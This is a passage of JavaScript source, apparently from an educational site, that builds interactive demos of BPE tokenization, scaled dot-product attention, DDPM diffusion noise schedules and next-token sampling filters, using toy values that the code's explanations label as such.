      $('[data-a=play]', box).textContent = on ? 'Pause' : 'Play';
      if (!on) render();
    });
    function learn() {
      model = aiBpeLearn(AI_REVIEWS.join('\n') + '\n' + f('text').value, MAX);
      ids = aiBpeIds(model);
      f('k').max = model.merges.length;
      k = Math.min(k, model.merges.length);
      $('[data-o=mcount]', box).textContent = '(' + model.merges.length + (model.merges.length < MAX ? ', until no pair appears twice' : '') + ')';
    }
    function render() {
      var text = f('text').value, toks = aiBpeEncode(text, model, k), prev = k ? aiBpeEncode(text, model, k - 1) : toks, m = model.merges[k - 1];
      f('k').value = k; $('[data-o=k-v]', box).textContent = k + ' of ' + model.merges.length;
      $('[data-o=chips]', box).innerHTML = toks.length ? toks.map(function (t, i) {
        return '<span class="pg-ai-tok t' + (i % 5) + (m && t === m.t ? ' is-new' : '') + '"><span>' + aiTokHtml(t) + '</span><small>' + (t in ids ? ids[t] : '?') + '</small></span>';
      }).join('') : '<span class="play-hint">Type some text above.</span>';
      var chars = Array.from(text).length, words = (text.trim().match(/\S+/g) || []).length, max = Math.max(1, chars);
      $('[data-o=counts]', box).innerHTML = [['Characters', chars, ''], ['Words', words, ''], ['BPE tokens', toks.length, ' (' + (toks.length ? aiN(chars / toks.length, 1) : '0') + ' characters per token)']].map(function (r, i) {
        return '<div class="pg-ai-bar' + (i === 2 ? ' hi' : '') + '"><span>' + r[0] + '</span><span class="pg-ai-track"><b style="width:' + (r[1] / max * 100).toFixed(1) + '%"></b></span><span>' + r[1] + '<small>' + r[2] + '</small></span></div>';
      }).join('');
      $('[data-o=merges]', box).innerHTML = model.merges.map(function (x, i) {
        return '<li class="' + (i < k ? 'done' : '') + (i === k - 1 ? ' cur' : '') + '"><button type="button" data-m="' + (i + 1) + '"><span class="pg-ai-mt">' + aiTokHtml(x.a) + '</span> + <span class="pg-ai-mt">' + aiTokHtml(x.b) + '</span> \u2192 <span class="pg-ai-mt">' + aiTokHtml(x.t) + '</span> <small>\u00d7' + x.n + ', ID ' + ids[x.t] + '</small></button></li>';
      }).join('');
      var list = $('[data-o=merges]', box), li = list.children[Math.max(0, k - 1)];
      if (li && list.scrollHeight > list.clientHeight) list.scrollTop = Math.max(0, li.offsetTop - list.offsetTop - list.clientHeight / 2);
      var say;
      if (!text.trim()) say = 'Type something to tokenize.';
      else if (!k) say = 'No merges yet: every character is its own token, so your text is ' + toks.length + ' tokens for ' + chars + ' characters. The vocabulary is just the ' + model.base.length + ' different characters in the training text. Press +1 merge.';
      else {
        var hits = 0; for (var i = 0; i < toks.length; i++) if (toks[i] === m.t) hits++;
        say = 'Merge ' + k + ' joined \u201c' + m.a.replace(/ /g, '\u00b7') + '\u201d and \u201c' + m.b.replace(/ /g, '\u00b7') + '\u201d into \u201c' + m.t.replace(/ /g, '\u00b7') + '\u201d, because that pair was the most frequent left in the training text (' + m.n + ' times). ' +
          (prev.length !== toks.length ? 'It appears ' + hits + ' time' + (hits === 1 ? '' : 's') + ' in your text, so your count fell from ' + prev.length + ' to ' + toks.length + ' tokens.' : 'It does not occur in your text, so your count stays at ' + toks.length + ' tokens.') +
          ' Vocabulary: ' + model.base.length + ' characters + ' + k + ' merges = ' + (model.base.length + k) + ' tokens.';
      }
      $('[data-o=say]', box).textContent = say;
    }
    var relearn = debounce(function () { loop.stop(); learn(); render(); }, 250);
    f('text').value = text0;
    f('text').addEventListener('input', relearn);
    f('k').addEventListener('input', function () { loop.stop(); k = parseInt(f('k').value, 10) || 0; render(); });
    $('[data-a=prev]', box).addEventListener('click', function () { loop.stop(); k = Math.max(0, k - 1); render(); });
    $('[data-a=next]', box).addEventListener('click', function () { loop.stop(); k = Math.min(model.merges.length, k + 1); render(); });
    $('[data-a=play]', box).addEventListener('click', function () { if (!loop.running() && k >= model.merges.length) { k = 0; render(); } loop.toggle(); });
    $('[data-o=merges]', box).addEventListener('click', function (e) {
      var b = e.target.closest ? e.target.closest('[data-m]') : null;
      if (b) { loop.stop(); k = +b.getAttribute('data-m'); render(); }
    });
    learn(); k = Math.max(0, Math.min(model.merges.length, k0)); render();
  };

  /* attention: scaled dot-product attention for one head, with toy vectors */
  var AI_DM = 8, AI_DK = 4;
  function aiMat(seed, rows, cols, sd) { // a fixed random-looking matrix, rounded like printed weights
    var rnd = aiRng(seed), m = [];
    for (var i = 0; i < rows; i++) { m.push([]); for (var j = 0; j < cols; j++) m[i].push(Math.round(aiGauss(rnd) * sd * 100) / 100); }
    return m;
  }
  var AI_WQ = aiMat(101, AI_DM, AI_DK, 0.7), AI_WK = aiMat(202, AI_DM, AI_DK, 0.7), AI_WV = aiMat(303, AI_DM, AI_DK, 0.7);
  function aiEmbed(word, pos) { // hash-seeded word vector plus a sinusoidal position signal
    var rnd = aiRng(aiHash(word)), v = [];
    for (var i = 0; i < AI_DM; i++) {
      var pe = i % 2 === 0 ? Math.sin(pos / Math.pow(10000, i / AI_DM)) : Math.cos(pos / Math.pow(10000, (i - 1) / AI_DM));
      v.push(Math.round((rnd() * 2 - 1) * 100) / 100 + 0.3 * pe);
    }
    return v;
  }
  function aiMatVec(v, M) { var out = []; for (var j = 0; j < M[0].length; j++) { var s = 0; for (var i = 0; i < v.length; i++) s += v[i] * M[i][j]; out.push(s); } return out; }
  function aiDot(a, b) { var s = 0; for (var i = 0; i < a.length; i++) s += a[i] * b[i]; return s; }
  function aiAttention(words, causal, scale) { // returns q, k, v per token and the full weight matrix
    var X = words.map(function (w, i) { return aiEmbed(w, i); });
    var Q = X.map(function (x) { return aiMatVec(x, AI_WQ); }), K = X.map(function (x) { return aiMatVec(x, AI_WK); }), V = X.map(function (x) { return aiMatVec(x, AI_WV); });
    var s = scale ? Math.sqrt(AI_DK) : 1, raw = [], scaled = [], A = [];
    Q.forEach(function (q, i) {
      raw.push(K.map(function (k) { return aiDot(q, k); }));
      scaled.push(raw[i].map(function (r, j) { return causal && j > i ? -Infinity : r / s; }));
      A.push(aiSoftmax(scaled[i]));
    });
    var O = A.map(function (row) { var o = [0, 0, 0, 0]; row.forEach(function (w, j) { for (var d = 0; d < AI_DK; d++) o[d] += w * V[j][d]; }); return o; });
    return { X: X, Q: Q, K: K, V: V, raw: raw, scaled: scaled, A: A, O: O, s: s };
  }
  function aiVecS(v) { return '[' + v.map(function (x) { return aiN(x, 2); }).join(' ') + ']'; }
  function aiWords(text) { return (String(text).toLowerCase().match(/[\p{L}\p{N}']+/gu) || []).slice(0, 10); }
  PLAY.attention = function (box) {
    var text0 = opt(box, 'value', 'the trail shoes run small so order a size up');
    function matHtml(name, M) {
      return '<div><p class="play-label">' + name + ' (8 \u00d7 4)</p><table class="pg-ai-mat"><tbody>' + M.map(function (r) { return '<tr>' + r.map(function (x) { return '<td>' + aiN(x) + '</td>'; }).join('') + '</tr>'; }).join('') + '</tbody></table></div>';
    }
    frame(box, 'Scaled dot-product attention', '' +
      '<label class="play-mini">Sentence (up to 10 words) <input class="play-input" data-f="text" maxlength="120"></label>' +
      '<div class="play-row wrap">' +
        '<label class="play-check"><input type="checkbox" data-f="causal"> <span>Causal mask (a token sees only itself and earlier tokens)</span></label>' +
        '<label class="play-check"><input type="checkbox" data-f="scale" checked> <span>Divide scores by \u221ad<sub>k</sub> = 2</span></label>' +
      '</div>' +
      '<p class="play-label">Click a token to make it the query</p>' +
      '<div class="pg-ai-chips" data-o="toks" role="group" aria-label="Tokens"></div>' +
      '<p class="pg-ai-eq" data-o="q"></p>' +
      '<div class="pg-ai-scroll"><table class="play-table pg-ai-t pg-ai-att"><thead><tr><th>Key token</th><th>Key k<sub>j</sub></th><th>Score q\u00b7k<sub>j</sub></th><th data-o="sh">\u00f7 2</th><th>Softmax weight</th><th>Value v<sub>j</sub></th></tr></thead><tbody data-o="rows"></tbody></table></div>' +
      '<p class="pg-ai-eq" data-o="out"></p>' +
      '<p class="play-result" data-o="say" aria-live="polite"></p>' +
      '<p class="play-label">All attention weights in % (rows: queries, columns: keys; click a row to select it)</p>' +
      '<div class="pg-ai-scroll"><table class="pg-ai-hm" data-o="hm"></table></div>' +
      '<details class="pg-ai-det"><summary>Show the toy weight matrices</summary><div class="pg-ai-mats">' + matHtml('W<sub>Q</sub>', AI_WQ) + matHtml('W<sub>K</sub>', AI_WK) + matHtml('W<sub>V</sub>', AI_WV) + '</div></details>' +
      '<p class="play-msg">Each token\'s vector x (d<sub>model</sub> = 8) is multiplied by three matrices to give a query q = xW<sub>Q</sub>, a key k = xW<sub>K</sub> and a value v = xW<sub>V</sub> (d<sub>k</sub> = 4). The query is compared with every key by a dot product, the scores are divided by \u221ad<sub>k</sub> so they do not grow with the vector size, softmax turns them into weights that add up to 1, and the output for the query is the weighted sum of the values: softmax(QK<sup>T</sup>/\u221ad<sub>k</sub>)V. <strong>The numbers are toy values:</strong> each word\'s vector comes from a hash of the word plus a small position signal, and the three matrices are fixed random-looking numbers, so which word attends to which means nothing here. In a trained model all of these are learned, and real models run dozens of such heads in parallel in every layer, with vectors of thousands of dimensions.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); }, words = [], sel = 0, R;
    function run() {
      words = aiWords(f('text').value);
      if (!words.length) words = ['type', 'a', 'sentence'];
      if (sel >= words.length) sel = words.length - 1;
      var causal = f('causal').checked, scale = f('scale').checked;
      R = aiAttention(words, causal, scale);
      var other = aiAttention(words, causal, !scale);
      $('[data-o=toks]', box).innerHTML = words.map(function (w, i) {
        return '<button type="button" class="pg-ai-tok t' + (i % 5) + (i === sel ? ' is-sel' : '') + '" data-i="' + i + '" aria-pressed="' + (i === sel) + '"><span>' + esc(w) + '</span><small>' + i + '</small></button>';
      }).join('');
      var q = R.Q[sel], row = R.A[sel];
      $('[data-o=q]', box).innerHTML = 'Query for \u201c' + esc(words[sel]) + '\u201d: x = ' + aiVec(R.X[sel]) + '<br>q = x W<sub>Q</sub> = ' + aiVec(q);
      $('[data-o=sh]', box).textContent = scale ? '\u00f7 \u221a4 = \u00f7 2' : 'not scaled';
      var top = row.indexOf(Math.max.apply(null, row));
      $('[data-o=rows]', box).innerHTML = words.map(function (w, j) {
        var masked = R.scaled[sel][j] === -Infinity;
        return '<tr class="' + (masked ? 'is-out' : '') + (j === top ? ' is-top' : '') + '"><td>' + esc(w) + '</td><td class="v" title="' + aiVec(R.K[j], 3) + '">' + aiVecS(R.K[j]) + '</td><td>' + aiN(R.raw[sel][j]) + '</td><td>' + (masked ? 'masked (\u2212\u221e)' : aiN(R.scaled[sel][j])) + '</td>' +
          '<td><span class="pg-ai-wbar"><b style="width:' + (row[j] * 100).toFixed(1) + '%"></b></span> ' + aiPct(row[j]) + '</td><td class="v" title="' + aiVec(R.V[j], 3) + '">' + aiVecS(R.V[j]) + '</td></tr>';
      }).join('');
      var contrib = row.map(function (w, j) { return [w, j]; }).sort(function (a, b) { return b[0] - a[0]; }).slice(0, 3);
      $('[data-o=out]', box).innerHTML = 'Output for \u201c' + esc(words[sel]) + '\u201d = \u03a3 weight \u00d7 v<sub>j</sub> = ' +
        contrib.map(function (c) { return aiN(c[0]) + ' \u00d7 v(' + esc(words[c[1]]) + ')'; }).join(' + ') + (row.length > 3 ? ' + \u2026' : '') + ' = <strong>' + aiVec(R.O[sel]) + '</strong>';
      var hm = '<thead><tr><th></th>' + words.map(function (w, j) { return '<th scope="col"><span>' + esc(w) + '</span></th>'; }).join('') + '</tr></thead><tbody>';
      R.A.forEach(function (r, i) {
        hm += '<tr class="' + (i === sel ? 'is-sel' : '') + '" data-i="' + i + '"><th scope="row">' + esc(words[i]) + '</th>' + r.map(function (w, j) {
          var masked = R.scaled[i][j] === -Infinity;
          return '<td class="' + (masked ? 'm' : '') + '" title="' + esc(words[i]) + ' \u2192 ' + esc(words[j]) + ': ' + aiPct(w) + '"><i style="opacity:' + (masked ? 0 : (0.06 + 0.94 * w)).toFixed(3) + '"></i><span>' + (masked ? '' : Math.round(w * 100)) + '</span></td>';
        }).join('') + '</tr>';
      });
      $('[data-o=hm]', box).innerHTML = hm + '</tbody>';
      var second = contrib[1], msg = '\u201c' + words[sel] + '\u201d attends most to \u201c' + words[top] + '\u201d (' + aiPct(row[top], 0) + ')' + (second && second[0] > 0 ? ', then \u201c' + words[second[1]] + '\u201d (' + aiPct(second[0], 0) + ')' : '') + '. Its output is that mix of the value vectors: it is what the next layer sees for \u201c' + words[sel] + '\u201d.';
      if (causal) msg += sel < words.length - 1 ? ' The causal mask hides the ' + (words.length - 1 - sel) + ' later token' + (words.length - 1 - sel === 1 ? '' : 's') + ', as in a model that writes left to right.' : ' As the last token it can see the whole sentence even with the causal mask.';
      if (causal && sel === 0) msg = '\u201c' + words[0] + '\u201d is the first token, so with the causal mask it can only attend to itself: 100%.';
      var otop = Math.max.apply(null, other.A[sel]);
      if (!(causal && sel === 0)) msg += scale ? ' Without dividing by 2 the top weight would be ' + aiPct(otop, 0) + ' instead of ' + aiPct(row[top], 0) + ': bigger scores make softmax peakier.' : ' Unscaled scores are twice as big, so softmax is peakier; scaled, the top weight would be ' + aiPct(otop, 0) + '.';
      $('[data-o=say]', box).textContent = msg;
    }
    f('text').value = text0;
    f('text').addEventListener('input', debounce(run, 200));
    f('causal').checked = opt(box, 'causal', 'off') === 'on';
    f('causal').addEventListener('change', run);
    f('scale').addEventListener('change', run);
    box.addEventListener('click', function (e) {
      var t = e.target.closest ? e.target.closest('[data-i]') : null;
      if (!t || !box.contains(t)) return;
      sel = +t.getAttribute('data-i'); run();
      if (t.tagName === 'BUTTON') { var b = $('[data-o=toks] [data-i="' + sel + '"]', box); if (b) b.focus(); }
    });
    sel = Math.min(3, aiWords(text0).length - 1); if (sel < 0) sel = 0;
    run();
  };

  /* diffusion: DDPM forward noising and an oracle reverse process on a tiny image */
  function aiSchedule(kind, T) { // beta[t] and alpha-bar[t] for t = 0..T (t = 0 is the clean image)
    var beta = [0], ab = [1], t, b;
    if (kind === 'cosine') { // Nichol and Dhariwal (2021), s = 0.008, betas clipped at 0.999
      var s = 0.008, fc = function (u) { var c = Math.cos((u / T + s) / (1 + s) * Math.PI / 2); return c * c; }, f0 = fc(0);
      for (t = 1; t <= T; t++) { b = Math.min(0.999, 1 - (fc(t) / f0) / (fc(t - 1) / f0)); beta.push(b); ab.push(ab[t - 1] * (1 - b)); }
    } else { // Ho et al. (2020): linear from 0.0001 to 0.02
      for (t = 1; t <= T; t++) { b = 1e-4 + (0.02 - 1e-4) * (t - 1) / (T - 1); beta.push(b); ab.push(ab[t - 1] * (1 - b)); }
    }
    return { beta: beta, ab: ab };
  }
  function aiPicture(kind) { // 24 x 24 pixels in [-1, 1], anti-aliased by 3 x 3 supersampling
    var N = 24, img = [], BG = -0.85;
    function poly(x, y, P) { var inside = false; for (var i = 0, j = P.length - 1; i < P.length; j = i++) { if ((P[i][1] > y) !== (P[j][1] > y) && x < (P[j][0] - P[i][0]) * (y - P[i][1]) / (P[j][1] - P[i][1]) + P[i][0]) inside = !inside; } return inside; }
    var UPPER = [[3, 17.5], [3, 9], [6.5, 7.5], [9, 10.5], [13, 12.5], [19, 14], [22, 15.8], [22.6, 17.5]];
    function at(x, y) {
      if (kind === 'shoe') {
        if (y >= 17 && y <= 19.6 && x >= 2 && x <= 23 - Math.max(0, y - 18) * 0.8) return 0.95;
        if (poly(x, y, UPPER)) return [[8.4, 10.6], [10.3, 11.7], [12.2, 12.6]].some(function (p) { return Math.hypot(x - p[0], y - p[1]) < 0.8; }) ? -0.4 : 0.55;
        return BG;
      }
      var d = Math.hypot(x - 12, y - 12);
      if (d > 10) return BG;
      if (Math.hypot(x - 8.5, y - 9) < 1.8 || Math.hypot(x - 15.5, y - 9) < 1.8) return BG;
      var m = Math.hypot(x - 12, y - 11.5);
      if (y > 13.2 && m > 4.6 && m < 6.2) return BG;
      return 0.85;
    }
    for (var r = 0; r < N; r++) {
      for (var c = 0; c < N; c++) {
        var s = 0;
        for (var i = 0; i < 3; i++) for (var j = 0; j < 3; j++) s += at(c + (j + 0.5) / 3, r + (i + 0.5) / 3);
        img.push(s / 9);
      }
    }
    return img;
  }
  function aiNoise(seed, n) { var rnd = aiRng(seed), e = []; for (var i = 0; i < n; i++) e.push(aiGauss(rnd)); return e; }
  function aiReverseStep(x, x0, sch, t, rnd) { // one DDPM step t -> t-1 with a perfect denoiser that knows x0
    var b = sch.beta[t], abt = sch.ab[t], abp = sch.ab[t - 1], c0 = Math.sqrt(abp) * b / (1 - abt), ct = Math.sqrt(1 - b) * (1 - abp) / (1 - abt), sd = t > 1 ? Math.sqrt((1 - abp) / (1 - abt) * b) : 0;
    return x.map(function (v, i) { return c0 * x0[i] + ct * v + (sd ? sd * aiGauss(rnd) : 0); });
  }
  PLAY.diffusion = function (box) {
    var T = 1000, N = 24, PX = 5, P = N * PX, CW = 640, CH = 150;
    var SCH = { linear: aiSchedule('linear', T), cosine: aiSchedule('cosine', T) };
    frame(box, 'Diffusion: adding noise and taking it away', '' +
      '<div class="play-row wrap">' +
        aiSelect('img', 'Image', [['smiley', 'Smiley'], ['shoe', 'Shoe']], opt(box, 'image', 'smiley') === 'shoe' ? 'shoe' : 'smiley') +
        '<label class="play-mini grow pg-ai-rng">Timestep t <span><input type="range" data-f="t" min="0" max="' + T + '" step="1" value="' + Math.max(0, Math.min(T, parseInt(opt(box, 't', '250'), 10) || 0)) + '" aria-label="Timestep t"><output data-o="t-v"></output></span></label>' +
      '</div>' +
      '<div class="play-row wrap">' + aiBtn('rev', 'Denoise from t = 1000') + aiBtn('noise', 'New noise', 1) + '<span class="play-hint">Click a pixel in any image to see its sum below.</span></div>' +
      '<div class="pg-ai-panels">' +
        '<figure>' + aiCv('x0', P, P, 'The clean image') + '<figcaption>Clean image x<sub>0</sub></figcaption></figure>' +
        '<figure>' + aiCv('eps', P, P, 'The Gaussian noise') + '<figcaption>Noise \u03b5</figcaption></figure>' +
        '<figure>' + aiCv('lin', P, P, 'Noisy image with the linear schedule') + '<figcaption data-o="cl">Linear schedule x<sub>t</sub></figcaption></figure>' +
        '<figure>' + aiCv('cos', P, P, 'Noisy image with the cosine schedule') + '<figcaption data-o="cc">Cosine schedule x<sub>t</sub></figcaption></figure>' +
      '</div>' +
      '<div class="pg-ai-scroll"><table class="play-table pg-ai-t"><thead><tr><th>Schedule</th><th>\u03b2<sub>t</sub></th><th>\u1fb1<sub>t</sub></th><th>Signal \u221a\u1fb1<sub>t</sub></th><th>Noise \u221a(1\u2212\u1fb1<sub>t</sub>)</th><th data-o="pxh">Selected pixel</th></tr></thead><tbody data-o="rows"></tbody></table></div>' +
      aiCv('chart', CW, CH, 'How much of the image survives at each timestep under the two schedules', 1) +
      '<p class="pg-ai-legend"><span><i class="pg-ai-ln helm"></i>linear: signal \u221a\u1fb1<sub>t</sub></span><span><i class="pg-ai-ln kelp"></i>cosine: signal \u221a\u1fb1<sub>t</sub></span><span><i class="pg-ai-ln hull"></i>current t</span></p>' +
      '<p class="play-result" data-o="say" aria-live="polite"></p>' +
      '<p class="play-msg">The forward process needs no learning: x<sub>t</sub> = \u221a\u1fb1<sub>t</sub> \u00b7 x<sub>0</sub> + \u221a(1 \u2212 \u1fb1<sub>t</sub>) \u00b7 \u03b5, where \u1fb1<sub>t</sub> is the product of (1 \u2212 \u03b2) over the first t steps of the schedule (T = 1,000 steps here, as in the original DDPM paper). Pixels run from \u22121 (black) to 1 (white). <strong>The reverse animation cheats:</strong> it uses the clean image to know exactly which noise to remove, a perfect denoiser. A real diffusion model never sees the clean image; a neural network is trained to predict the noise \u03b5 from x<sub>t</sub> and t, and generation runs this same reverse loop starting from pure noise, steered by a text prompt. Image models also work on a compressed latent rather than the pixels, and modern samplers need far fewer than 1,000 steps.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); }, cvs = {}, x0, eps, seed = 1, px = 12 * N + 12, rev = null, lastSay = 0;
    ['x0', 'eps', 'lin', 'cos', 'chart'].forEach(function (k) { cvs[k] = $('[data-o=' + k + ']', box); });
    var loop = aiLoop(box, function () {
      for (var i = 0; i < 10 && rev.t > 0; i++) {
        rev.lin = aiReverseStep(rev.lin, x0, SCH.linear, rev.t, rev.rnd);
        rev.cos = aiReverseStep(rev.cos, x0, SCH.cosine, rev.t, rev.rnd);
        rev.t--;
      }
      f('t').value = rev.t; render(Date.now() - lastSay > 1000 || rev.t === 0);
      return rev.t > 0;
    }, 33, function (on) { $('[data-a=rev]', box).textContent = on ? 'Stop' : 'Denoise from t = 1000'; if (!on) render(true); });
    function forward(sch, t) { var a = Math.sqrt(sch.ab[t]), b = Math.sqrt(1 - sch.ab[t]); return x0.map(function (v, i) { return a * v + b * eps[i]; }); }
    function paint(cv, vals, scale, c) {
      var ctx = aiCanvas(cv, P, P); if (!ctx) return;
      for (var i = 0; i < N * N; i++) { ctx.fillStyle = aiGray((Math.max(-1, Math.min(1, vals[i] / scale)) + 1) * 127.5); ctx.fillRect((i % N) * PX, Math.floor(i / N) * PX, PX, PX); }
      ctx.strokeStyle = c.hull; ctx.lineWidth = 1.5; ctx.strokeRect((px % N) * PX - 0.75, Math.floor(px / N) * PX - 0.75, PX + 1.5, PX + 1.5);
    }
    function render(full) {
      var t = parseInt(f('t').value, 10) || 0, c = aiColors(box), L = SCH.linear, C = SCH.cosine;
      if (rev && rev.t !== t) rev = loop.running() ? rev : null;
      var xl = rev ? rev.lin : forward(L, t), xc = rev ? rev.cos : forward(C, t);
      $('[data-o=t-v]', box).textContent = t + ' of ' + T;
      paint(cvs.x0, x0, 1, c); paint(cvs.eps, eps, 3, c); paint(cvs.lin, xl, 1, c); paint(cvs.cos, xc, 1, c);
      $('[data-o=cl]', box).innerHTML = 'Linear schedule x<sub>' + t + '</sub>' + (rev ? ' (reverse)' : '');
      $('[data-o=cc]', box).innerHTML = 'Cosine schedule x<sub>' + t + '</sub>' + (rev ? ' (reverse)' : '');
      $('[data-o=pxh]', box).textContent = 'Pixel (row ' + (Math.floor(px / N) + 1) + ', column ' + (px % N + 1) + ')';
      $('[data-o=rows]', box).innerHTML = [['Linear', L, xl], ['Cosine', C, xc]].map(function (r) {
        var s = r[1], a = Math.sqrt(s.ab[t]), b = Math.sqrt(1 - s.ab[t]);
        return '<tr><td>' + r[0] + '</td><td>' + (t ? aiN(s.beta[t], 4) : '\u2013') + '</td><td>' + aiN(s.ab[t], 4) + '</td><td>' + aiN(a, 3) + '</td><td>' + aiN(b, 3) + '</td><td>' +
          (rev ? aiN(r[2][px], 2) + ' (reverse chain)' : aiN(a, 2) + ' \u00d7 ' + aiN(x0[px], 2) + ' + ' + aiN(b, 2) + ' \u00d7 ' + aiN(eps[px], 2) + ' = ' + aiN(r[2][px], 2)) + '</td></tr>';
      }).join('');
      var ctx = aiCanvas(cvs.chart, CW, CH);
      if (ctx) {
        var l = 40, rgt = CW - 18, top = 10, bot = CH - 26;
        ctx.strokeStyle = c['line-soft']; ctx.lineWidth = 1; ctx.font = '11px ' + c.font; ctx.fillStyle = c['ink-3'];
        for (var g = 0; g <= 4; g++) { var y = bot - g / 4 * (bot - top); ctx.beginPath(); ctx.moveTo(l, y); ctx.lineTo(rgt, y); ctx.stroke(); ctx.textAlign = 'right'; ctx.fillText(aiN(g / 4, 2), l - 5, y + 4); }
        ctx.textAlign = 'center';
        for (g = 0; g <= T; g += 200) ctx.fillText(String(g), l + g / T * (rgt - l), bot + 14);
        ctx.fillText('timestep t', (l + rgt) / 2, CH - 2);
        [[L, c.helm], [C, c.kelp]].forEach(function (p) {
          ctx.strokeStyle = p[1]; ctx.lineWidth = 2.2; ctx.beginPath();
          for (var u = 0; u <= T; u += 5) { var yy = bot - Math.sqrt(p[0].ab[u]) * (bot - top), xx = l + u / T * (rgt - l); if (u) ctx.lineTo(xx, yy); else ctx.moveTo(xx, yy); }
          ctx.stroke();
          ctx.fillStyle = p[1]; ctx.beginPath(); ctx.arc(l + t / T * (rgt - l), bot - Math.sqrt(p[0].ab[t]) * (bot - top), 4, 0, 7); ctx.fill();
        });
        ctx.strokeStyle = c.hull; ctx.lineWidth = 1.5; ctx.beginPath(); ctx.moveTo(l + t / T * (rgt - l), top); ctx.lineTo(l + t / T * (rgt - l), bot); ctx.stroke();
      }
      if (!full) return;
      lastSay = Date.now();
      var sl = Math.sqrt(L.ab[t]), sc = Math.sqrt(C.ab[t]), msg;
      if (rev) msg = rev.t === 0 ? 'Done: after 1,000 reverse steps both chains land exactly on the clean image. With a perfect denoiser the schedule hardly matters; with a real, imperfect one, the cosine schedule\'s gentler start makes the early steps easier to learn.' :
        'Reverse step ' + (T - t) + ' of 1,000 (now at t = ' + t + '): each step predicts the noise in x<sub>t</sub>, removes a little of it and adds back a smaller amount of fresh noise, so the image emerges gradually.';
      else if (t === 0) msg = 't = 0 is the clean image: nothing added yet.';
      else {
        msg = 'At t = ' + t + ' the linear schedule keeps ' + aiN(sl, 2) + ' of the image and mixes in ' + aiN(Math.sqrt(1 - L.ab[t]), 2) + ' of noise; the cosine schedule keeps ' + aiN(sc, 2) + ' and mixes in ' + aiN(Math.sqrt(1 - C.ab[t]), 2) + '. ';
        if (sl > 0.9 && sc > 0.9) msg += 'Early steps add very little noise, so both images are still clear.';
        else if (sl < 0.05 && sc < 0.05) msg += 'Both are now essentially pure noise: this is where generation starts.';
        else if (sl < 0.15 && sc > 0.25) msg += 'The linear schedule has already all but destroyed the image while cosine still keeps some: linear wastes its last few hundred steps on near-pure noise, which is why the cosine schedule was proposed.';
        else if (sc > sl) msg += 'Cosine destroys the image more evenly over the 1,000 steps; linear destroys it faster in the middle.';
        else msg += 'Both are partway: drag on and watch where each one loses the shape.';
      }
      var say = $('[data-o=say]', box); say.innerHTML = msg; say.className = 'play-result' + (rev && rev.t === 0 ? ' ok' : '');
    }
    function setImage() { x0 = aiPicture(f('img').value); }
    f('img').addEventListener('change', function () { loop.stop(); rev = null; setImage(); render(true); });
    f('t').addEventListener('input', function () { loop.stop(); rev = null; render(true); });
    $('[data-a=noise]', box).addEventListener('click', function () { loop.stop(); rev = null; seed++; eps = aiNoise(seed * 131, N * N); render(true); });
    $('[data-a=rev]', box).addEventListener('click', function () {
      if (loop.running()) { loop.stop(); return; }
      var start = T; f('t').value = start;
      rev = { t: start, lin: forward(SCH.linear, start), cos: forward(SCH.cosine, start), rnd: aiRng(seed * 977 + 5) };
      render(true); loop.start();
    });
    ['x0', 'eps', 'lin', 'cos'].forEach(function (k) {
      cvs[k].addEventListener('click', function (e) {
        var p = aiAt(cvs[k], e, P, P); if (!p) return;
        px = Math.max(0, Math.min(N - 1, Math.floor(p.y / PX))) * N + Math.max(0, Math.min(N - 1, Math.floor(p.x / PX)));
        render(true);
      });
    });
    aiOnTheme(box, function () { render(false); });
    setImage(); eps = aiNoise(seed * 131, N * N); render(true);
  };

  /* sampling: temperature, top-k, top-p and min-p on a next-token distribution */
  var AI_NEXT = [ // made-up logits for the token after "These trail shoes run"
    [' small', 3.1], [' true', 2.8], [' large', 2.3], [' big', 1.9], [' narrow', 1.6], [' half', 1.1], [' well', 0.9],
    [' fast', 0.6], [' wide', 0.5], [' great', 0.2], [' smoothly', -0.4], [' out', -0.8], [' hot', -1.3], [' purple', -2.6], [' banana', -3.6]
  ];
  function aiFilter(logits, temp, topK, topP, minP) { // temperature, then top-k, then top-p, then min-p
    var n = logits.length, i, keep = [], why = [], probs;
    for (i = 0; i < n; i++) { keep.push(true); why.push(''); }
    if (temp <= 0) { // greedy: only the most likely token survives
      var best = 0; for (i = 1; i < n; i++) if (logits[i] > logits[best]) best = i;
      probs = logits.map(function (l, j) { return j === best ? 1 : 0; });
      for (i = 0; i < n; i++) if (i !== best) { keep[i] = false; why[i] = 'T = 0'; }
    } else probs = aiSoftmax(logits.map(function (l) { return l / temp; }));
    var order = probs.map(function (p, j) { return j; }).sort(function (a, b) { return probs[b] - probs[a] || a - b; });
    function renorm() { var s = 0; for (var j = 0; j < n; j++) if (keep[j]) s += probs[j]; return s; }
    if (topK > 0) order.forEach(function (j, r) { if (r >= topK && keep[j]) { keep[j] = false; why[j] = 'top-k'; } });
    var cum = [], s = renorm(), acc = 0;
    if (topP < 1) {
      order.forEach(function (j) {
        if (!keep[j]) return;
        if (acc >= topP - 1e-12) { keep[j] = false; why[j] = 'top-p'; } else { acc += probs[j] / s; cum[j] = acc; }
      });
    }
    if (minP > 0) {
      var pmax = 0; for (i = 0; i < n; i++) if (keep[i] && probs[i] > pmax) pmax = probs[i];
      for (i = 0; i < n; i++) if (keep[i] && probs[i] < minP * pmax) { keep[i] = false; why[i] = 'min-p'; }
    }
    s = renorm();
    var fin = probs.map(function (p, j) { return keep[j] && s ? p / s : 0; });
    return { temp: probs, final: fin, keep: keep, why: why, order: order, cum: cum };
  }
  function aiDraw(final, r) { var acc = 0; for (var i = 0; i < final.length; i++) { acc += final[i]; if (r < acc) return i; } for (i = final.length - 1; i >= 0; i--) if (final[i] > 0) return i; return 0; }
  function aiEntropy(p) { var h = 0; p.forEach(function (x) { if (x > 0) h -= x * Math.log2(x); }); return h; }
  PLAY.sampling = function (box) {
    var t0 = Math.max(0, Math.min(2, parseFloat(opt(box, 'temperature', '1'))));
    if (!isFinite(t0)) t0 = 1;
    var base = aiSoftmax(AI_NEXT.map(function (x) { return x[1]; }));
    frame(box, 'Choosing the next token', '' +
      '<p class="pg-ai-prompt">These trail shoes run <span data-o="last">\u2026</span></p>' +
      '<div class="play-row wrap">' +
        aiRange('temp', 'Temperature', 0, 2, 0.05, t0) +
        aiSelect('k', 'Top-k', [['0', 'off'], ['1', '1'], ['2', '2'], ['3', '3'], ['5', '5'], ['10', '10']], '0') +
        aiRange('p', 'Top-p', 0.05, 1, 0.05, 1) +
        aiRange('minp', 'Min-p', 0, 0.5, 0.01, 0) +
      '</div>' +
      '<div class="play-row wrap"><span class="play-hint">Presets:</span>' +
